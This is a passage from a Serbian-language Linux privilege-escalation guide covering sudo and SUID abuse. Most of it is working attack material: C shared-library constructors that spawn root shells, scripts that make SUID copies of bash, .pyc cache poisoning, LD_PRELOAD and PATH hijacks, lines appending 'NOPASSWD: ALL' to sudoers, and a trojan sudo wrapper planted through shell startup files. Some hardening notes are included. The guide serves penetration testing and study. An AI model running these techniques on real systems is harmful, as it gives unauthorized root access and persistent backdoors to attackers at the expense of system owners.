    (ALL) SETENV: /opt/scripts/admin_tasks.sh
```

Ovaj primer, **zasnovan na HTB mašini Admirer**, bio je **ranjiv** na **preuzimanje kontrole nad PYTHONPATH-om** radi učitavanja proizvoljne Python biblioteke dok se skripta izvršava kao root:

```bash
sudo PYTHONPATH=/dev/shm/ /opt/scripts/admin_tasks.sh
```

### <span class="translation-source-anchor" id="writable-__pycache__--pyc-poisoning-in-sudo-allowed-python-imports"></span>Trovanje upisivog `__pycache__` / `.pyc` pri Python uvozima dozvoljenim preko sudo-a

Ako **Python skripta dozvoljena preko sudo-a** uvozi modul čiji direktorijum paketa sadrži **upisiv `__pycache__`**, možda možete da zamenite keširani `.pyc` i izvršite kod kao privilegovani korisnik pri sledećem uvozu.<sup>[[30]](#references)</sup>

- Zašto funkcioniše:
  - CPython skladišti keš bajtkoda u `__pycache__/module.cpython-<ver>.pyc`.<sup>[[31]](#references)</sup>.
  - Interpreter proverava **zaglavlje** (magični broj i metapodatke vremenske oznake/haša povezane sa izvornim kodom), a zatim izvršava marshal-ovani objekat koda sačuvan iza tog zaglavlja.
  - Ako možete da **obrišete i ponovo napravite** keširanu datoteku zato što je direktorijum upisiv, možete da zamenite i `.pyc` datoteku u vlasništvu root-a u koju ne možete da upisujete.
- Uobičajen put:
  - `sudo -l` prikazuje Python skriptu ili omotač koji možete da pokrenete kao root.
  - Ta skripta uvozi lokalni modul iz `/opt/app/`, `/usr/local/lib/...` itd.
  - Direktorijum `__pycache__` uvezenog modula upisiv je za vašeg korisnika ili za sve korisnike.

Brza provera:

```bash
sudo -l
find / -type d -name __pycache__ -writable 2>/dev/null
find / -type f -path '*/__pycache__/*.pyc' -ls 2>/dev/null
```

Ako možete da pregledate privilegovanu skriptu, utvrdite koji se moduli uvoze i gde se nalazi njihova keširana verzija:<sup>[[32]](#references)</sup>

```bash
grep -R "^import \\|^from " /opt/target/ 2>/dev/null
python3 - <<'PY'
import importlib.util
spec = importlib.util.find_spec("target_module")
print(spec.origin)
print(spec.cached)
PY
```

Postupak zloupotrebe:

1. Pokrenite skriptu dozvoljenu preko sudo-a jednom kako bi Python napravio ispravnu keširanu datoteku, ako ona već ne postoji.
2. Pročitajte prvih 16 bajtova iz ispravne datoteke `.pyc` i upotrebite ih u zatrovanoj datoteci.
3. Kompajlirajte objekat koda sa korisnim sadržajem, pretvorite ga u bajtove pomoću `marshal.dumps(...)`, obrišite originalnu keširanu datoteku i ponovo je napravite tako što ćete spojiti originalno zaglavlje sa svojim zlonamernim bajtkodom.
4. Ponovo pokrenite skriptu dozvoljenu preko sudo-a kako bi se vaš korisnički sadržaj izvršio pri uvozu kao root.

Važne napomene:

- Ponovna upotreba originalnog zaglavlja je ključna jer Python proverava metapodatke keša u odnosu na izvornu datoteku, a ne da li se telo bajtkoda zaista podudara sa izvornim kodom.
- Ovo je naročito korisno kada je izvorna datoteka u vlasništvu root-a i nije upisiva, ali jeste direktorijum `__pycache__` koji je sadrži.
- `PYTHONDONTWRITEBYTECODE=1` i `python -B` sprečavaju Python da upisuje nove datoteke `.pyc`; one **ne** sprečavaju učitavanje već važećeg, napadačem zamenjenog keša. Ključno pitanje je da li korisnik sa nižim privilegijama može da zameni keš koji će privilegovani uvoz prihvatiti. Python proverava metapodatke o vremenskoj oznaci/veličini ili hešu pre učitavanja keširanog bajtkoda. Pogledajte [referencu za Python uvoz](https://docs.python.org/3.12/reference/import.html#cached-bytecode-invalidation) i [dokumentaciju komandne linije](https://docs.python.org/3.12/using/cmdline.html#envvar-PYTHONDONTWRITEBYTECODE).

Minimalni oblik dokaza koncepta:

```python
import marshal, pathlib, subprocess, tempfile

pyc = pathlib.Path("/opt/app/__pycache__/target.cpython-312.pyc")
header = pyc.read_bytes()[:16]
payload = "import os; os.system('cp /bin/bash /tmp/rbash && chmod 4755 /tmp/rbash')"

with tempfile.TemporaryDirectory() as d:
    src = pathlib.Path(d) / "x.py"
    src.write_text(payload)
    code = compile(src.read_text(), str(src), "exec")
    pyc.unlink()
    pyc.write_bytes(header + marshal.dumps(code))

subprocess.run(["sudo", "/opt/app/runner.py"])
```

Hardening:

- Uverite se da nijedan direktorijum na putanji za uvoz privilegovanog Pythona nije upisiv korisnicima sa nižim privilegijama, uključujući `__pycache__`.
- Proverite vlasništvo i dozvole direktorijuma keša, uključujući postojeće datoteke `.pyc`. Onemogućavanje upisivanja bajtkoda može da smanji stvaranje novih keševa, ali ne čini bezopasnim postojeći keš koji može da se zameni.
- Sa lokalnim Python modulima i direktorijumima keša koji su upisivi postupajte isto kao sa upisivim skriptama ljuske ili deljenim bibliotekama koje izvršava root.

### <span class="translation-source-anchor" id="bash_env-preserved-via-sudo-env_keep--root-shell"></span>BASH_ENV sačuvan putem sudo env_keep → root ljuska

Ako sudoers čuva `BASH_ENV` (npr. `Defaults env_keep+="ENV BASH_ENV"`), možete da iskoristite ponašanje Bash-a pri pokretanju u neinteraktivnom režimu za izvršavanje proizvoljnog koda kao root prilikom pokretanja dozvoljene komande.<sup>[[24]](#references)</sup>

- Zašto ovo funkcioniše: Kod neinteraktivnih ljuski, Bash obrađuje `$BASH_ENV` i učitava tu datoteku pre pokretanja ciljne skripte. Mnoga sudo pravila dozvoljavaju pokretanje skripte ili omotača ljuske. Ako sudo čuva `BASH_ENV`, vaša datoteka se učitava sa root privilegijama.<sup>[[23]](#references)</sup>

- Requirements:
  - Sudo pravilo koje možete da pokrenete (bilo koje odredište koje neinteraktivno poziva `/bin/bash`, ili bilo koja bash skripta).
  - `BASH_ENV` je prisutan u `env_keep` (proverite pomoću `sudo -l`).

- PoC:

```bash
cat > /dev/shm/shell.sh <<'EOF'
#!/bin/bash
/bin/bash
EOF
chmod +x /dev/shm/shell.sh
BASH_ENV=/dev/shm/shell.sh sudo /usr/bin/systeminfo   # or any permitted script/binary that triggers bash
# You should now have a root shell
```

- Hardening:
  - Uklonite `BASH_ENV` (i `ENV`) iz `env_keep`, a prednost dajte opciji `env_reset`.
  - Izbegavajte omotače ljuske za komande dozvoljene preko sudo-a; koristite minimalne binarne datoteke.
  - Razmotrite sudo evidentiranje I/O operacija i upozoravanje pri upotrebi sačuvanih promenljivih okruženja.

### <span class="translation-source-anchor" id="terraform-via-sudo-with-preserved-home-env_reset"></span>Terraform preko sudo-a uz sačuvan HOME (!env_reset)

Kada sudo dozvoljava pokretanje Terraform-a kao korisnika sa višim privilegijama, `!env_reset` je znak da treba proveriti koje promenljive okruženja zaista opstaju prema tom konkretnom pravilu. Potvrdite efektivnu vrednost promenljive `HOME` ili `TF_CLI_CONFIG_FILE` pre nego što datoteku `.terraformrc` ili `terraform.rc` koju pozivalac može da menja smatrate aktivnom konfiguracijom CLI-ja. Stavka `provider_installation.dev_overrides` je relevantna samo ako fiksna Terraform komanda učitava tog provajdera i ako pozivalac može da postavi njegovu izvršnu datoteku u izabrani direktorijum.<sup>[[25]](#references)</sup>

- Усмерите обавезног добављача ка директоријуму у који може да уписује и поставите злонамерни додатак назван по добављачу (нпр. `terraform-provider-examples`):

```hcl
# ~/.terraformrc
provider_installation {
  dev_overrides {
    "previous.htb/terraform/examples" = "/dev/shm"
  }
  direct {}
}
```

```bash
cat >/dev/shm/terraform-provider-examples <<'EOF'
#!/bin/bash
cp /bin/bash /var/tmp/rootsh
chown root:root /var/tmp/rootsh
chmod 6777 /var/tmp/rootsh
EOF
chmod +x /dev/shm/terraform-provider-examples
sudo /usr/bin/terraform -chdir=/opt/examples apply
```

Terraform неће успети да обави руковање са Go додатком, али ће пре него што се угаси покренути корисни терет као root и оставити SUID шкољку.

### <span class="translation-source-anchor" id="tf_var-overrides--symlink-validation-bypass"></span>Заобилажење провере симболичких веза + замене променљивих TF_VAR

Terraform променљиве се могу проследити путем `TF_VAR_<name>` променљивих окружења ако их одређено sudo правило чува. За **читање** преко симболичке везе извора потребан је и добављач који прати везу и копира заштићени садржај на одредиште доступно позиваоцу. За **упис** преко симболичке везе одредишта засебно је потребан унос одредишта који контролише позивалац и привилеговани добављач који прати везу при упису; каснији заказани посао само је једна од могућих последица. Пре тестирања било ког приступа, прегледајте тачно sudo одобрење, релевантне `.tf` датотеке, изабрану конфигурацију CLI-ја и власништво над путањама помоћу само команди за читање, као што су `sudo -l`, `stat` и `readlink`. Слабе лексичке провере као што је `strcontains(var.source_path, "/root/examples/") && !strcontains(var.source_path, "..")` не разрешавају симболичке везе:<sup>[[25]](#references)</sup>

```bash
mkdir -p /dev/shm/root/examples
ln -s /root/root.txt /dev/shm/root/examples/flag
TF_VAR_source_path=/dev/shm/root/examples/flag sudo /usr/bin/terraform -chdir=/opt/examples apply
cat /home/$USER/docker/previous/public/examples/flag
```

Terraform разрешава симболичку везу и копира стварну датотеку `/root/root.txt` на одредиште читљиво нападачу. Исти приступ може да се употреби за **упис** у привилеговане путање тако што се унапред направе симболичке везе одредишта (нпр. усмери се одредишна путања добављача унутар `/etc/cron.d/`).

### requiretty / !requiretty

На неким старијим дистрибуцијама, sudo може бити подешен са опцијом `requiretty`, која приморава sudo да се покреће само из интерактивног TTY-ја. Ако је постављено `!requiretty` (или опција изостаје), sudo може да се извршава из неинтерактивних окружења као што су обрнуте шкољке, cron послови или скрипте.

```bash
Defaults !requiretty
```

Ово само по себи није директна рањивост, али проширује ситуације у којима се sudo правила могу злоупотребити без потребе за пуним PTY-јем.

### <span class="translation-source-anchor" id="sudo-env_keeppath--insecure-secure_path--path-hijack"></span>Sudo env_keep+=PATH / небезбедан secure_path → отимање PATH-а

Ако `sudo -l` приказује `env_keep+=PATH` или `secure_path` који садржи ставке у које нападач може да уписује (нпр. `/home/<user>/bin`), неквалификована спољна команда унутар циља дозвољеног преко sudo-а може бити замењена.<sup>[[3]](#references)</sup> И одсуство ефективног `secure_path` заслужује проверу **ако** окружење команде под sudo-ом чува путању коју контролише позивалац `PATH`; само одсуство не доказује да је то случај. Прочитајте дозвољену скрипту без покретања, а затим проверите тачно правило за RunAs и аргументе, ефективну путању претраге команди и неки ранији директоријум који је могуће мењати и претраживати, а који садржи име команде. Аутентификација, `NOEXEC`, уграђене команде шкољке и апсолутне путање до команди могу утицати на исход.

- Услови: sudo правило (често `NOPASSWD`) које покреће скрипту/бинарну датотеку која позива команде без апсолутних путања (`free`, `df`, `ps` итд.) и уписива ставка PATH-а која се прва претражује.

```bash
cat > ~/bin/free <<'EOF'
#!/bin/bash
chmod +s /bin/bash
EOF
chmod +x ~/bin/free
sudo /usr/local/bin/system_status.sh   # calls free → runs our trojan
bash -p                                # root shell via SUID bit
```

### <span class="translation-source-anchor" id="sudo-execution-bypassing-paths"></span>Извршавање sudo-а које заобилази путање
**Пређите** на читање других датотека или користите **симболичке везе**. На пример, у датотеци sudoers: _hacker10 ALL= (root) /bin/less /var/log/\*_

```bash
sudo less /var/logs/anything
less>:e /etc/shadow #Jump to read other files using privileged less
```

```bash
ln /etc/shadow /var/log/new
sudo less /var/log/new #Use symlinks to read any file
```

Ако се користи **џокер-знак** (\*), још је лакше:

```bash
sudo less /var/log/../../etc/shadow #Read shadow
sudo less /var/log/something /etc/shadow #Red 2 files
```

**Мере заштите**: [https://blog.compass-security.com/2012/10/dangerous-sudoers-entries-part-5-recapitulation/](https://blog.compass-security.com/2012/10/dangerous-sudoers-entries-part-5-recapitulation/)

### <span class="translation-source-anchor" id="sudo-commandsuid-binary-without-command-path"></span>Sudo команда/SUID бинарна датотека без путање до команде

Ako je **sudo dozvola** dodeljena jednoj komandi **bez navođenja putanje**: _hacker10 ALL= (root) less_ , možete to da iskoristite promenom promenljive PATH

```bash
export PATH=/tmp:$PATH
#Put your backdoor in /tmp and name it "less"
sudo less
```

Ova tehnika može da se koristi i ako **suid** binarna datoteka **izvršava drugu komandu bez navođenja putanje do nje (uvek proverite pomoću** _**strings**_ **sadržaj sumnjive SUID binarne datoteke)**.

[Primeri korisnog tereta za izvršavanje.](../../processes-crontab-systemd-dbus/payloads-to-execute.md)

### <span class="translation-source-anchor" id="suid-binary-with-command-path"></span>SUID binarna datoteka sa putanjom do komande

Ako **suid** binarna datoteka **izvršava drugu komandu uz navođenje putanje do nje**, možete pokušati da **izvezete funkciju** nazvanu po komandi koju poziva suid datoteka.

Na primer, ako suid binarna datoteka poziva _**/usr/sbin/service apache2 start**_ , pokušajte da napravite funkciju i izvezete je:

```bash
function /usr/sbin/service() { cp /bin/bash /tmp && chmod +s /tmp/bash && /tmp/bash -p; }
export -f /usr/sbin/service
```

Zatim, kada pozovete suid binarnu datoteku, izvršiće se ta funkcija

### <span class="translation-source-anchor" id="custom-suid-copy-wrappers"></span>Prilagođene SUID omotnice za kopiranje

SUID uslužni program u vlasništvu root korisnika koji prihvata putanje izvora i odredišta može preći dve različite granice poverenja. Ako sastavlja komandu ljuske iz bilo kog od argumenata (na primer, prosleđivanjem konstruisane komande `cp` funkciji `system()`), metaznakovi ljuske mogu da izvrše drugu komandu sa efektivnim privilegijama programa. Čak i ako bezbedno poziva `cp` bez ljuske, neograničeno odredište može da omogući proizvoljno pisanje privilegijama u datoteke kao što je `/etc/passwd`. Proverite obradu argumenata omotnice, ponašanje efektivnog UID-a, ograničenja odredišta i da li kopirana datoteka zadržava sadržaj koji kontroliše pozivalac; generička greška komande `cp` ili sam SUID bit nisu dokaz ni za jednu od ovih mogućnosti. Pasivno utvrdite binarnu datoteku i dozvole pre bilo kakvog ručnog testiranja.

### <span class="translation-source-anchor" id="writable-script-executed-by-a-suid-wrapper"></span>Izmenljiva skripta koju izvršava SUID omotnica

Česta pogrešna konfiguracija prilagođene aplikacije jeste SUID omotnica binarne datoteke u vlasništvu root korisnika koja izvršava skriptu, dok samu skriptu mogu da menjaju korisnici sa niskim privilegijama.

Uobičajeni obrazac:

```c
int main(void) {
    system("/bin/bash /usr/local/bin/backup.sh");
}
```

Ako je `/usr/local/bin/backup.sh` izmenljiva, možete da dodate komande korisnog tereta, a zatim da izvršite SUID omotnicu:

```bash
echo 'cp /bin/bash /var/tmp/rootbash; chmod 4755 /var/tmp/rootbash' >> /usr/local/bin/backup.sh
/usr/local/bin/backup_wrap
/var/tmp/rootbash -p
```

Brze provere:

```bash
find / -perm -4000 -type f 2>/dev/null
strings /path/to/suid_wrapper | grep -E '/bin/bash|\\.sh'
ls -l /usr/local/bin/backup.sh
```

Ovaj vektor napada naročito je čest kod omotnica za „održavanje“/„pravljenje rezervnih kopija“ koje se isporučuju u direktorijumu `/usr/local/bin`.

### <span class="translation-source-anchor" id="ld_preload--ld_library_path"></span>LD_PRELOAD i **LD_LIBRARY_PATH**

Promenljiva okruženja **LD_PRELOAD** koristi se za navođenje jedne ili više deljenih biblioteka (datoteka .so) koje će učitavač učitati pre svih ostalih, uključujući i standardnu C biblioteku (`libc.so`). Taj proces se naziva prethodno učitavanje biblioteke.

Međutim, radi očuvanja bezbednosti sistema i sprečavanja zloupotrebe ove funkcije, naročito kod **suid/sgid** izvršnih datoteka, sistem primenjuje određene uslove:

- Učitavač zanemaruje **LD_PRELOAD** za izvršne datoteke kod kojih se stvarni korisnički ID (_ruid_) ne podudara sa efektivnim korisničkim ID-om (_euid_).
- Kod izvršnih datoteka sa suid/sgid bitom unapred se učitavaju samo biblioteke iz standardnih putanja koje takođe imaju suid/sgid bit.

До ескалације привилегија може доћи ако можете да извршавате команде помоћу `sudo`, а излаз команде `sudo -l` садржи ставку **env_keep+=LD_PRELOAD**. Ова конфигурација омогућава да се променљива окружења **LD_PRELOAD** задржи и препозна чак и када се команде извршавају помоћу `sudo`, што може довести до извршавања произвољног кода са повишеним привилегијама.<sup>[[9]](#references)</sup>

```
Defaults        env_keep += LD_PRELOAD
```

Сачувајте као **/tmp/pe.c**

```c
#include <stdio.h>
#include <sys/types.h>
#include <stdlib.h>

void _init() {
    unsetenv("LD_PRELOAD");
    setgid(0);
    setuid(0);
    system("/bin/bash");
}
```

Затим га **преведите** помоћу:

```bash
cd /tmp
gcc -fPIC -shared -o pe.so pe.c -nostartfiles
```

На крају, **ескалирајте привилегије** покретањем

```bash
sudo LD_PRELOAD=./pe.so <COMMAND> #Use any command you can run with sudo
```

> [!CAUTION]
> Сличан начин ескалације привилегија може да се злоупотреби ако нападач контролише променљиву окружења **LD_LIBRARY_PATH** , јер тиме контролише путању на којој ће се претраживати библиотеке.

```c
#include <stdio.h>
#include <stdlib.h>

static void hijack() __attribute__((constructor));

void hijack() {
        unsetenv("LD_LIBRARY_PATH");
        setresuid(0,0,0);
        system("/bin/bash -p");
}
```

```bash
# Compile & execute
cd /tmp
gcc -o /tmp/libcrypt.so.1 -shared -fPIC /home/user/tools/sudo/library_path.c
sudo LD_LIBRARY_PATH=/tmp <COMMAND>
```

### <span class="translation-source-anchor" id="suid-binary--so-injection"></span>SUID бинарна датотека – убацивање .so библиотеке

Када наиђете на бинарну датотеку са дозволама **SUID** која делује необично, добро је проверити да ли правилно учитава датотеке **.so** . То можете да проверите покретањем следеће команде:<sup>[[17]](#references)</sup>

```bash
strace <SUID-BINARY> 2>&1 | grep -i -E "open|access|no such file"
```

На пример, појава грешке попут _"open(“/path/to/.config/libcalc.so”, O_RDONLY) = -1 ENOENT (Не постоји таква датотека или директоријум)"_ указује на могућност експлоатације.

Да бисте је експлоатисали, направите C датотеку, на пример _"/path/to/.config/libcalc.c"_, која садржи следећи код:

```c
#include <stdio.h>
#include <stdlib.h>

static void inject() __attribute__((constructor));

void inject(){
    system("cp /bin/bash /tmp/bash && chmod +s /tmp/bash && /tmp/bash -p");
}
```

Овај код, након превођења и извршавања, настоји да повиси привилегије изменом дозвола за датотеке и покретањем љуске са повишеним привилегијама.

Преведите наведену C датотеку у датотеку дељеног објекта (.so) помоћу:

```bash
gcc -shared -o /path/to/.config/libcalc.so -fPIC /path/to/.config/libcalc.c
```

На крају, покретање рањиве SUID бинарне датотеке требало би да активира експлоатацију и омогући потенцијално компромитовање система.

## <span class="translation-source-anchor" id="shared-object-hijacking"></span>Отимање дељеног објекта

```bash
# Lets find a SUID using a non-standard library
ldd some_suid
something.so => /lib/x86_64-linux-gnu/something.so

# The SUID also loads libraries from a custom location where we can write
readelf -d payroll  | grep PATH
0x000000000000001d (RUNPATH)            Library runpath: [/development]
```

Сада када смо пронашли SUID бинарну датотеку која учитава библиотеку из фасцикле у коју можемо да уписујемо, направимо у тој фасцикли библиотеку са потребним именом:

```c
//gcc src.c -fPIC -shared -o /development/libshared.so
#include <stdio.h>
#include <stdlib.h>

static void hijack() __attribute__((constructor));

void hijack() {
        setresuid(0,0,0);
        system("/bin/bash -p");
}
```

Ако добијете грешку као што је

```shell-session
./suid_bin: symbol lookup error: ./suid_bin: undefined symbol: a_function_name
```

то значи да библиотека коју сте направили мора да садржи функцију под називом `a_function_name`.

### GTFOBins

[**GTFOBins**](https://gtfobins.github.io) је уређен списак Unix бинарних датотека које нападач може да искористи за заобилажење локалних безбедносних ограничења. [**GTFOArgs**](https://gtfoargs.github.io/) је исти такав списак за случајеве када можете да **убаците само аргументе** у команду.

Пројекат прикупља легитимне функције Unix бинарних датотека које се могу злоупотребити за излазак из ограничених љуски, ескалацију или задржавање повишених привилегија, пренос датотека, покретање љуски са слушајућом и обрнутом везом и обављање других задатака након експлоатације.

```bash
gdb -nx -ex '!sh' -ex quit
sudo mysql -e '! /bin/sh'
strace -o /dev/null /bin/sh
sudo awk 'BEGIN {system("/bin/sh")}'
```


{{#ref}}
https://gtfobins.github.io/
{{#endref}}


{{#ref}}
https://gtfoargs.github.io/
{{#endref}}

### FallOfSudo

Ако можете да приступите команди `sudo -l`, помоћу алатке [**FallOfSudo**](https://github.com/CyberOne-Security/FallofSudo) можете да проверите да ли она проналази начин за експлоатацију неког sudo правила.

### <span class="translation-source-anchor" id="reusing-sudo-tokens"></span>Поновна употреба sudo токена

Ако имате **приступ команди sudo** , али не и лозинку, можете да ескалирате привилегије тако што ћете **сачекати извршавање sudo команде, а затим отети токен сесије**.<sup>[[18]](#references)</sup>

Zahtevi za eskalaciju privilegija:

- Već imate shell kao korisnik „_sampleuser_“
- „_sampleuser_“ je **koristio `sudo`** za izvršavanje nečega u **poslednjih 15 minuta** (to je podrazumevano trajanje sudo tokena koji nam omogućava da koristimo `sudo` bez unošenja lozinke)
- `cat /proc/sys/kernel/yama/ptrace_scope` ima vrednost 0
- `gdb` je dostupan (možete da ga otpremite)

(Možete privremeno da omogućite `ptrace_scope` pomoću `echo 0 | sudo tee /proc/sys/kernel/yama/ptrace_scope` ili trajno izmenom `/etc/sysctl.d/10-ptrace.conf` i postavljanjem vrednosti `kernel.yama.ptrace_scope = 0`)

Ako su ispunjeni svi ovi zahtevi, **možete da eskalirate privilegije pomoću:** [**https://github.com/nongiach/sudo_inject**](https://github.com/nongiach/sudo_inject)

- **Prvi eksploat** (`exploit.sh`) će napraviti binarnu datoteku `activate_sudo_token` u direktorijumu _/tmp_. Možete da je upotrebite da **aktivirate sudo token u svojoj sesiji** (nećete automatski dobiti root shell; izvršite `sudo su`):

```bash
bash exploit.sh
/tmp/activate_sudo_token
sudo su
```

- **Drugi eksploat** (`exploit_v2.sh`) će napraviti sh shell u direktorijumu _/tmp_ , **u vlasništvu root korisnika i sa setuid bitom**

```bash
bash exploit_v2.sh
/tmp/sh -p
```

- **Treći eksploat** (`exploit_v3.sh`) će **napraviti sudoers datoteku** koja čini **sudo tokene trajnim i omogućava svim korisnicima da koriste sudo**

```bash
bash exploit_v3.sh
sudo su
```

### <span class="translation-source-anchor" id="varrunsudotsusername"></span>/var/run/sudo/ts/\<Korisničko ime>

Ako imate **dozvolu za pisanje** u direktorijumu ili u neku od datoteka napravljenih u njemu, možete da upotrebite binarni fajl [**write_sudo_token**](https://github.com/nongiach/sudo_inject/tree/master/extra_tools) da biste **napravili sudo token za korisnika i PID**.\
Na primer, ako možete da prepišete datoteku _/var/run/sudo/ts/sampleuser_ i imate shell kao taj korisnik sa PID-om 1234, možete da **dobijete sudo privilegije** bez poznavanja lozinke, ovako:

```bash
./write_sudo_token 1234 > /var/run/sudo/ts/sampleuser
```

### /etc/sudoers, /etc/sudoers.d

Datoteka `/etc/sudoers` i datoteke u direktorijumu `/etc/sudoers.d` određuju ko može da koristi `sudo` i na koji način. Ove datoteke **podrazumevano mogu da čitaju samo korisnik root i grupa root**.\
**Ako** možete da **čitate** ovu datoteku, možda ćete moći da **dođete do zanimljivih informacija**, a ako možete da **pišete** u bilo koju datoteku, moći ćete da **eskalirate privilegije**.

```bash
ls -l /etc/sudoers /etc/sudoers.d/
ls -ld /etc/sudoers.d/
```

Ako imate dozvolu za pisanje, možete da je zloupotrebite

```bash
echo "$(whoami) ALL=(ALL) NOPASSWD: ALL" >> /etc/sudoers
echo "$(whoami) ALL=(ALL) NOPASSWD: ALL" >> /etc/sudoers.d/README
```

Još jedan način za zloupotrebu ovih dozvola:

```bash
# makes it so every terminal can sudo
echo "Defaults !tty_tickets" > /etc/sudoers.d/win
# makes it so sudo never times out
echo "Defaults timestamp_timeout=-1" >> /etc/sudoers.d/win
```

### DOAS

Postoje alternative binarnom fajlu `sudo`, poput `doas` za OpenBSD; ne zaboravite da proverite njegovu konfiguraciju u datoteci `/etc/doas.conf`

```bash
permit nopass demo as root cmd vim
permit nopass demo as root cmd python3
permit nopass keepenv demo as root cmd /opt/backup.sh
```

Ako `doas` dozvoljava upotrebu editora ili interpretera, proverite mogućnosti za zaobilaženje ograničenja u stilu GTFOBins:

```bash
doas vim
:!/bin/sh
```

Pravilo `doas` koje omogućava root pristup originalnom alatu `dstat`, zasnovanom na Pythonu, takođe je vredno provere putanje do dodataka. У његовом [приручнику](https://github.com/dstat-real/dstat/blob/master/docs/dstat.1) и [изворном коду](https://github.com/dstat-real/dstat/blob/master/dstat) наводе се `/usr/share/dstat/` и `/usr/local/share/dstat/` као локације за додатке `dstat_*.py`. Ако тренутни корисник може да уписује у локацију коју инсталирана верзија заиста користи и да је претражује, изабрани додатак може да се покрене са идентитетом RunAs из `doas`. Проверите ефективно правило, начин претраживања додатака у тој верзији, дозволе или ACL-ове директоријума и родитељских директоријума, као и то да ли позивалац може да изабере додатак; само правило за `dstat` или директоријум у који може да се уписује представљају само назнаку. Друге имплементације `dstat` могу да користе другачије системе додатака. Пасивно прегледајте метаподатке, без учитавања додатка.

### <span class="translation-source-anchor" id="sudo-hijacking"></span>Отмица команде sudo

Ако знате да се **корисник обично повезује са машином и користи `sudo`** за повећање привилегија, а добили сте приступ љусци у контексту тог корисника, можете **да направите нову извршну датотеку sudo** која ће извршити ваш код као root, а затим и корисникову команду. Затим, **измените $PATH** контекста корисника (на пример, додавањем нове путање у .bash_profile) како би се при покретању команде sudo извршила ваша извршна датотека sudo.

Имајте на уму да ћете, ако корисник користи другу љуску (не bash), морати да измените друге датотеке да бисте додали нову путању. На пример, [sudo-piggyback](https://github.com/APTy/sudo-piggyback) мења `~/.bashrc`, `~/.zshrc`, `~/.bash_profile`. Други пример можете пронаћи у [bashdoor.py](https://github.com/n00py/pOSt-eX/blob/master/empire_modules/bashdoor.py)

Или покретањем нечег попут:

```bash
cat >/tmp/sudo <<EOF
#!/bin/bash
/usr/bin/sudo whoami > /tmp/privesc
/usr/bin/sudo "\$@"
EOF
chmod +x /tmp/sudo
echo ‘export PATH=/tmp:$PATH’ >> $HOME/.zshenv # or ".bashrc" or any other

# From the victim
zsh
echo $PATH
sudo ls
```

## <span class="translation-source-anchor" id="shared-library"></span>Дељена библиотека

### ld.so

Датотека `/etc/ld.so.conf` показује **одакле потичу учитане конфигурационе датотеке**. Обично ова датотека садржи следећу путању: `include /etc/ld.so.conf.d/*.conf`

То значи да ће се читати конфигурационе датотеке из `/etc/ld.so.conf.d/*.conf`. Ова конфигурациона датотека **упућује на друге фасцикле** у којима ће се **тражити** **библиотеке** . На пример, садржај датотеке `/etc/ld.so.conf.d/libc.conf` је `/usr/local/lib`. **То значи да ће систем тражити библиотеке унутар фасцикле `/usr/local/lib`**.

Ако из неког разлога **корисник има дозволе за уписивање** у било коју од наведених путања: `/etc/ld.so.conf`, `/etc/ld.so.conf.d/`, било коју датотеку унутар `/etc/ld.so.conf.d/` или било коју фасциклу наведену у конфигурационој датотеци унутар `/etc/ld.so.conf.d/*.conf`, можда ће моћи да повећа привилегије.\
Погледајте **како да искористите ову погрешну конфигурацију** на следећој страници:


{{#ref}}
../../interesting-files-permissions/ld.so.conf-example.md
{{#endref}}

### RPATH

```
level15@nebula:/home/flag15$ readelf -d flag15 | egrep "NEEDED|RPATH"
 0x00000001 (NEEDED)                     Shared library: [libc.so.6]
 0x0000000f (RPATH)                      Library rpath: [/var/tmp/flag15]

level15@nebula:/home/flag15$ ldd ./flag15
 linux-gate.so.1 =>  (0x0068c000)
 libc.so.6 => /lib/i386-linux-gnu/libc.so.6 (0x00110000)
 /lib/ld-linux.so.2 (0x005bb000)
```

Копирањем библиотеке у `/var/tmp/flag15/`, програм ће је користити на тој локацији, како је наведено у променљивој `RPATH`.

```
level15@nebula:/home/flag15$ cp /lib/i386-linux-gnu/libc.so.6 /var/tmp/flag15/

level15@nebula:/home/flag15$ ldd ./flag15
 linux-gate.so.1 =>  (0x005b0000)
 libc.so.6 => /var/tmp/flag15/libc.so.6 (0x00110000)
 /lib/ld-linux.so.2 (0x00737000)
```

Затим направите злонамерну библиотеку у `/var/tmp` помоћу `gcc -fPIC -shared -static-libgcc -Wl,--version-script=version,-Bstatic exploit.c -o libc.so.6`

```c
#include<stdlib.h>
#define SHELL "/bin/sh"

int __libc_start_main(int (*main) (int, char **, char **), int argc, char ** ubp_av, void (*init) (void), void (*fini) (void), void (*rtld_fini) (void), void (* stack_end))
{
 char *file = SHELL;
 char *argv[] = {SHELL,0};
 setresuid(geteuid(),geteuid(), geteuid());
 execve(file,argv,0);
}
```

## <span class="translation-source-anchor" id="capabilities"></span>Могућности

Могућности система Linux процесу обезбеђују **подскуп доступних root привилегија**. Ово ефективно дели root **привилегије на мање и засебне јединице**. Свака од ових јединица затим се може независно доделити процесима. На овај начин се смањује укупан скуп привилегија, чиме се умањује ризик од експлоатације.\
Прочитајте следећу страницу да бисте **сазнали више о могућностима и начинима њихове злоупотребе**:


{{#ref}}
../../interesting-files-permissions/linux-capabilities.md
{{#endref}}

## <span class="translation-source-anchor" id="directory-permissions"></span>Дозволе директоријума

У директоријуму, **бит за „извршавање“** значи да погођени корисник може да уђе у фасциклу помоћу команде „**cd**“.\
Бит **„читање“** значи да корисник може да **излиста** **датотеке**, а бит **„писање“** значи да корисник може да **брише** и **креира** нове **датотеке**.

## <span class="translation-source-anchor" id="acls"></span>ACL-ови

Листе контроле приступа (ACL-ови) представљају додатни слој дискреционих дозвола који може да **надјача традиционалне дозволе ugo/rwx**. Ове дозволе побољшавају контролу приступа датотекама и директоријумима тако што омогућавају или ускраћују права одређеним корисницима који нису власници нити су чланови групе. Овај ниво **детаљности омогућава прецизније управљање приступом**. Више детаља можете пронаћи [**овде**](https://linuxconfig.org/how-to-manage-acls-on-linux).<sup>[[19]](#references)</sup>

**Доделите** кориснику „kali“ дозволе за читање и писање над датотеком:

```bash
setfacl -m u:kali:rw file.txt
#Set it in /etc/sudoers or /etc/sudoers.d/README (if the dir is included)

setfacl -b file.txt #Remove the ACL of the file
```

**Пронађите** на систему датотеке са одређеним ACL-овима:

```bash
getfacl -t -s -R -p /bin /etc /home /opt /root /sbin /usr /tmp 2>/dev/null
```

### <span class="translation-source-anchor" id="hidden-acl-backdoor-on-sudoers-drop-ins"></span>Скривена ACL задња врата у датотекама sudoers.d

Честа погрешна конфигурација је датотека у `/etc/sudoers.d/` у власништву корисника root, са режимом `440`, која ипак даје приступ писању непривилегованом кориснику путем ACL-а.

```bash
ls -l /etc/sudoers.d/*
getfacl /etc/sudoers.d/<file>
```

